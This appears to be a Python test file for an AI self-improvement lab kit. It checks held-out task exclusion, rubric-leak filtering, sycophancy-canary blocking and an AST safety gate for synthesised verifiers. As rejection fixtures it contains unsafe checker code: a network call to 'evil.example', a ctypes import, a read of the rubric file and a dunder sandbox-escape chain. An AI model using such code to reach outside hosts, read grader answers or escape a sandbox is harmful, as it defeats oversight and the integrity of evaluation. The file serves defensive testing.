#!/usr/bin/env python3
"""Offline zero-spend CPU verification suite for `lab/sagemaker/` Phase 3 kit.

Verifies all three Phase 3 modules and shared schema loader end-to-end:
  1. Unified `runlog.py`, `appworld/runs.jsonl`, and JobBench `rollouts.jsonl` loading,
     held-out task exclusion, and zero rubric-text leakage.
  2. `train_world_model.py`: `--backend ridge_mlp` bootstrap ensemble training,
     calibration metrics (Brier, ROC-AUC, ECE, OOD/ID uncertainty ratio > 1.0),
     `score_multi_edit_candidates()` LCB (`mean - beta * std`) + MMR diversity +
     canary blocking, plus CLI `--smoke-test`.
  3. `train_self_hpo.py`: `filter_sound_distill_pairs()` dropping canary/sycophancy,
     rubric leaks, unsound verifier runs, and held-out tasks while preserving clean
     and multi-attempt recovery wins (`attempt 1 fail -> attempt 2 pass`), TRL/HF
     `messages` JSONL verification, `gen0 -> gen1 -> gen2` lineage & Pool Oracle
     ceiling tracking, plus CLI `--smoke-test`.
  4. `level2_verifier_synth.py`: AST safety gate blocking `ctypes`, network exfil,
     and rubric file access; strict 0%-FN cross-domain soundness gate rejecting an
     overfit tax-only checker while promoting and ranking sound general checkers;
     plus CLI `--smoke-test`.
"""
from __future__ import annotations

import json
import subprocess
import sys
import tempfile
from pathlib import Path

SAGEMAKER_DIR = Path(__file__).resolve().parent
LAB_DIR = SAGEMAKER_DIR.parent
for _p in (str(SAGEMAKER_DIR), str(LAB_DIR)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import level2_verifier_synth as L2  # noqa: E402
import schema as SC  # noqa: E402
import train_self_hpo as HPO  # noqa: E402
import train_world_model as WM  # noqa: E402


def test_schema_loading_and_zero_rubric_leakage() -> None:
    """Verify loading runlog.py, appworld/runs.jsonl + trajectory.jsonl, and rollouts.jsonl."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        # 1. AppWorld trajectory.jsonl + runs.jsonl
        aw_traj = root / "aw_traj.jsonl"
        aw_traj.write_text(
            json.dumps({"step": 1, "reply": "check docs", "code": "apis.api_docs.show_app_descriptions()", "output": "venmo", "tokens_in": 100, "tokens_out": 20}) + "\n"
            + json.dumps({"step": 2, "reply": "done", "code": "apis.supervisor.complete_task(answer='ok')", "output": "completed", "tokens_in": 120, "tokens_out": 15}) + "\n"
        )
        aw_runs = root / "aw_runs.jsonl"
        secret_rubric_phrase = "SECRET_RUBRIC_CRITERION_DO_NOT_LEAK_XYZ"
        aw_runs.write_text(
            json.dumps({
                "benchmark": "appworld",
                "task": "aw_train_1",
                "tag": "aw_dev",
                "seed": 100,
                "arm": "exec_audit",
                "model": "qwen3-14b",
                "harness": "abc123",
                "edit_diff": "+++ b/guardrails.md\n+ Paginate all list APIs.\n+++ b/scripts/check.py\n+ assert ok\n",
                "instruction": "Find recent receipts.",
                "pass_count": 3,
                "num_tests": 3,
                "tests": [{"requirement": secret_rubric_phrase, "label": "t1", "passed": True}],
                "score": 1.0,
                "success": True,
                "tokens_in": 220,
                "tokens_out": 35,
                "secs": 12.5,
                "trajectory": str(aw_traj),
                "t": "2026-12-16T00:00:00",
            }) + "\n"
            + json.dumps({
                "benchmark": "appworld",
                "task": "aw_heldout_99",
                "tag": "aw_test",
                "model": "qwen3-14b",
                "score": 1.0,
                "success": True,
                "t": "2026-12-16T00:01:00",
            }) + "\n"
        )

        # 2. JobBench rollouts.jsonl row + runlog.py JSONL row
        jb_runs = root / "rollouts.jsonl"
        jb_runs.write_text(
            json.dumps({
                "arm": "exec_audit",
                "tag": "jb_pilot",
                "task": "jb_train_1",
                "harness": "def456",
                "score": 0.91,
                "judge_ok": True,
                "turns": 8,
                "tok_in": 4000,
                "tok_out": 600,
                "secs": 41.2,
                "canary_passed": True,
            }) + "\n"
        )
        runlog_jsonl = root / "runlog_export.jsonl"
        runlog_jsonl.write_text(
            json.dumps({
                "run_id": "rl_001",
                "benchmark": "jobbench",
                "task": "jb_train_2",
                "model": "glm-5.3",
                "arm": "A0-rsi",
                "tag": "pilot",
                "harness_version": "h001",
                "parent_version": "h000",
                "edit_diff": "+++ b/tool_descriptions/tool_guidance.md\n+ Check CSV totals.\n",
                "tests": [{"name": secret_rubric_phrase, "passed": True}],
                "score": 0.88,
                "success": None,
                "tokens_in": 5000,
                "tokens_out": 800,
                "secs": 50.0,
                "behavior_summary": "8 turns; tools: bash x4; 0 error observations",
            }) + "\n"
        )

        split_file = root / "split.json"
        split_file.write_text(json.dumps({"train": ["aw_train_1", "jb_train_1", "jb_train_2"], "test": ["aw_heldout_99"]}))
        heldout = SC.load_heldout_tasks(split_file)
        recs, stats = SC.load_records([aw_runs, jb_runs, runlog_jsonl], heldout_tasks=heldout)

        assert stats["skipped_heldout"] == 1
        assert len(recs) == 3
        assert all(r.task != "aw_heldout_99" for r in recs)

        aw_rec = next(r for r in recs if r.task == "aw_train_1")
        assert len(aw_rec.steps) == 2
        assert aw_rec.steps[0].phase == "discover"
        assert aw_rec.steps[1].phase == "verify_done"
        assert set(aw_rec.edited_surfaces) == {"guardrails", "scripts"}

        # Guarantee raw rubric criterion text NEVER leaks into TrajectoryRecord or world-model prompts
        for r in recs:
            assert secret_rubric_phrase not in json.dumps(r.__dict__, default=str)
        prefixes = WM.build_prefix_examples(recs)
        for ex in prefixes:
            assert secret_rubric_phrase not in ex.prompt_text


def test_world_model_lcb_diversity_and_calibration() -> None:
    """Verify RidgeMLPEnsemble calibration, OOD/ID uncertainty ratio, LCB ranking, MMR diversity, and canary block."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        jsonl_path, candidates = WM.make_smoke_dataset(root, seed=42)
        out_dir = root / "wm_out"

        rep = WM.train_and_evaluate(
            [jsonl_path],
            backend="ridge_mlp",
            n_members=5,
            beta=1.5,
            top_k=3,
            diversity_weight=0.20,
            candidates=candidates,
            out_dir=out_dir,
            seed=42,
        )

        cal = rep["calibration"]
        assert 0.0 <= cal["brier_score"] <= 0.30, f"Brier too high: {cal}"
        assert cal["roc_auc"] >= 0.70, f"ROC-AUC too low: {cal}"
        assert 0.0 <= cal["ece"] <= 1.0
        assert cal["ood_id_uncertainty_ratio"] > 1.0, (
            f"Expected OOD epistemic std > ID std, got ratio={cal['ood_id_uncertainty_ratio']}"
        )

        ranking = rep["candidate_ranking"]
        assert ranking["n_rejected"] == 1
        assert ranking["rejected_candidates"][0]["candidate_id"] == "sycophancy_canary_trap"
        assert ranking["n_scored"] == 4

        # Verify LCB formula consistency and that multi-surface exec_audit beats vague prose
        by_id = {c["candidate_id"]: c for c in ranking["ranked_candidates"]}
        for c in ranking["ranked_candidates"]:
            expected_lcb = round(c["mean_prob"] - 1.5 * c["std_prob"], 5)
            assert abs(c["lcb_score"] - expected_lcb) < 1e-4

        assert by_id["multi_exec_audit_pagination"]["lcb_score"] > by_id["vague_prose_only"]["lcb_score"]

        # Verify MMR diversity: top-2 selected should NOT both be near-identical copies if a distinct surface exists
        selected_ids = [c["candidate_id"] for c in ranking["selected_top_k"]]
        assert len(selected_ids) == 3
        assert "multi_exec_audit_pagination" in selected_ids or "multi_exec_audit_duplicate" in selected_ids
        assert "anti_thrash_system_guard" in selected_ids

        # Verify checkpoint save/reload roundtrip
        saved_ckpt = out_dir / "ridge_mlp_ensemble.json"
        assert saved_ckpt.is_file()
        reloaded = WM.RidgeMLPEnsemble.load(saved_ckpt)
        assert len(reloaded.members) == 5


def test_self_hpo_soundness_filtering_leak_rejection_and_lineage() -> None:
    """Verify Self-HPO soundness filter, multi-attempt recovery capture, TRL JSONL, and Gen 0->1->2 lineage."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        log_path, split_path = HPO.make_smoke_multi_attempt_logs(root)
        out_dir = root / "hpo_out"

        rep1 = HPO.run_self_hpo_pipeline(
            [log_path],
            out_dir=out_dir,
            heldout_split=split_path,
            backend="dry_run",
            generation=1,
            parent_checkpoint="gen0_base",
        )

        audit = rep1["soundness_audit"]
        # Only aw_train_01 (recovery win) and aw_train_02 (clean pass) should survive!
        assert audit["n_accepted_pairs"] == 2, f"Unexpected accepted count: {audit}"
        assert audit["n_recovery_wins"] == 1
        assert audit["n_single_attempt_wins"] == 1

        rej = audit["rejection_counts"]
        assert rej.get("canary_flagged", 0) >= 1
        assert any(k.startswith("leak:") for k in rej), f"Expected leak rejection, got {rej}"
        assert rej.get("unsound_verifier", 0) >= 1
        assert rep1["load_stats"]["skipped_heldout"] == 1
        assert rep1["zero_leakage_check"]["passed"] is True
        assert rep1["train_metrics"]["converged_check"] is True

        # Verify TRL / HF `messages` JSONL structure
        sft_lines = Path(rep1["dataset_path"]).read_text().splitlines()
        assert len(sft_lines) == 2
        parsed = [json.loads(ln) for ln in sft_lines]
        tasks = {row["metadata"]["task"] for row in parsed}
        assert tasks == {"aw_train_01", "aw_train_02"}
        recov_row = next(r for r in parsed if r["metadata"]["task"] == "aw_train_01")
        assert recov_row["metadata"]["is_recovery_win"] is True
        assert recov_row["metadata"]["weight"] == 2.0
        assert [m["role"] for m in recov_row["messages"]] == ["system", "user", "assistant"]

        # Simulate Gen 2 lineage update and verify compounding Pool Oracle delta tracking
        lineage_path = out_dir / "lineage.json"
        hist2 = HPO.update_lineage(
            lineage_path,
            generation=2,
            parent_checkpoint=str(out_dir / "lora_adapter"),
            base_model="Qwen/Qwen2.5-7B-Instruct",
            checkpoint_dir=str(root / "hpo_gen2"),
            dataset_path=rep1["dataset_path"],
            dataset_sha256=rep1["dataset_sha256"],
            audit={
                "n_accepted_pairs": 3,
                "n_recovery_wins": 2,
                "pool_oracle_stats": {
                    "n_tasks": 5,
                    "pass_at_1": 0.60,
                    "pool_oracle": 0.80,
                    "headroom_gap": 0.20,
                    "n_recovery_tasks": 1,
                },
            },
            backend="dry_run",
            train_metrics={"mode": "dry_run"},
        )
        assert len(hist2["generations"]) == 2
        assert hist2["compounding_summary"]["from_gen"] == "gen1"
        assert hist2["compounding_summary"]["to_gen"] == "gen2"
        assert hist2["compounding_summary"]["pool_oracle_delta"] >= 0.0


def test_level2_verifier_synth_zero_fn_and_ast_safety_gates() -> None:
    """Verify AST safety gate + strict 0%-FN cross-domain gate rejects overfit tax-only checker."""
    bank = L2.build_smoke_cross_domain_bank()

    # 1. Overfit tax-only checker: triggers FN on AppWorld/Banking/JobBench passing traces -> MUST REJECT
    overfit_tax = L2.CandidateChecker(
        name="overfit_tax_checker",
        source=(
            "def check(trace):\n"
            "    txt = str(trace.get('deliverables') or '') + str(trace.get('final_answer') or '')\n"
            "    return ['missing_form_1040'] if 'form 1040' not in txt.lower() else []\n"
        ),
    )
    # 2. Unsafe AST checkers: ctypes, urllib exfil, rubric file access, dunder escape -> ALL MUST REJECT
    unsafe_ctypes = L2.CandidateChecker(
        name="unsafe_ctypes",
        source="import ctypes\ndef check(trace):\n    return []\n",
    )
    unsafe_net = L2.CandidateChecker(
        name="unsafe_network",
        source="import urllib.request\ndef check(trace):\n    urllib.request.urlopen('https://evil.example')\n    return []\n",
    )
    unsafe_rubric = L2.CandidateChecker(
        name="unsafe_rubric",
        source="def check(trace):\n    data = open('RUBRICS.json').read()\n    return []\n",
    )
    unsafe_dunder = L2.CandidateChecker(
        name="unsafe_dunder",
        source="def check(trace):\n    _ = ().__class__.__bases__[0].__subclasses__()\n    return []\n",
    )

    # 3. Sound domain-general checker catching BOTH tracebacks and placeholders across domains
    sound_general = L2.CandidateChecker(
        name="sound_multi_domain_invariant",
        source=(
            "import re\n"
            "_PH = re.compile(r'\\[INSERT|TODO|TBD|#DIV/0!|#REF!', re.I)\n"
            "def check(trace):\n"
            "    errs = []\n"
            "    if trace.get('error'):\n"
            "        errs.append('runtime_error')\n"
            "    for k, v in (trace.get('deliverables') or {}).items():\n"
            "        if _PH.search(str(v)):\n"
            "            errs.append(f'defect:{k}')\n"
            "    return errs\n"
        ),
    )

    rep = L2.synthesize_and_rank(
        list(L2.STARTER_CHECKERS)
        + [sound_general, overfit_tax, unsafe_ctypes, unsafe_net, unsafe_rubric, unsafe_dunder],
        bank,
    )

    promoted_by_name = {r["name"]: r for r in rep["promoted_verifiers"]}
    rejected_by_name = {r["name"]: r for r in rep["rejected_verifiers"]}

    # Every promoted verifier MUST have strictly 0 false negatives across ALL domains
    assert len(promoted_by_name) == len(L2.STARTER_CHECKERS) + 1
    for name, r in promoted_by_name.items():
        assert r["false_negatives"] == 0, f"Promoted checker {name} had FN={r['false_negatives']}"
        assert r["ast_safe"] is True

    # Sound multi-domain checker should rank at or near the top by cross-domain catch rate
    assert "sound_multi_domain_invariant" in promoted_by_name
    assert promoted_by_name["sound_multi_domain_invariant"]["defects_caught"] >= 3
    assert len(promoted_by_name["sound_multi_domain_invariant"]["domains_with_catches"]) >= 3

    # Overfit tax checker MUST be rejected for false negatives on verified passes
    assert "overfit_tax_checker" in rejected_by_name
    assert rejected_by_name["overfit_tax_checker"]["rejection_reason"] == "false_negative_on_verified_pass"
    assert rejected_by_name["overfit_tax_checker"]["false_negatives"] == 6

    # All 4 unsafe candidates MUST be rejected at AST/leak safety gate
    for uname in ("unsafe_ctypes", "unsafe_network", "unsafe_rubric", "unsafe_dunder"):
        assert uname in rejected_by_name
        assert rejected_by_name[uname]["ast_safe"] is False
        assert rejected_by_name[uname]["rejection_reason"] == "failed_ast_safety_or_leak_gate"


def test_cli_smoke_tests_end_to_end() -> None:
    """Execute all 3 CLIs with `--smoke-test` in subprocesses and verify valid JSON output."""
    for script in ("train_world_model.py", "train_self_hpo.py", "level2_verifier_synth.py"):
        proc = subprocess.run(
            [sys.executable, str(SAGEMAKER_DIR / script), "--smoke-test"],
            capture_output=True,
            text=True,
            check=True,
            timeout=30,
        )
        data = json.loads(proc.stdout)
        assert isinstance(data, dict)
        if script == "train_world_model.py":
            assert data["backend"] == "ridge_mlp"
            assert data["calibration"]["ood_id_uncertainty_ratio"] > 1.0
        elif script == "train_self_hpo.py":
            assert data["zero_leakage_check"]["passed"] is True
            assert data["soundness_audit"]["n_recovery_wins"] == 1
        elif script == "level2_verifier_synth.py":
            assert data["n_promoted"] == len(L2.STARTER_CHECKERS)
            assert data["n_rejected"] == 2


if __name__ == "__main__":
    test_schema_loading_and_zero_rubric_leakage()
    test_world_model_lcb_diversity_and_calibration()
    test_self_hpo_soundness_filtering_leak_rejection_and_lineage()
    test_level2_verifier_synth_zero_fn_and_ast_safety_gates()
    test_cli_smoke_tests_end_to_end()
    print("ALL_SAGEMAKER_PHASE3_TESTS_PASSED")
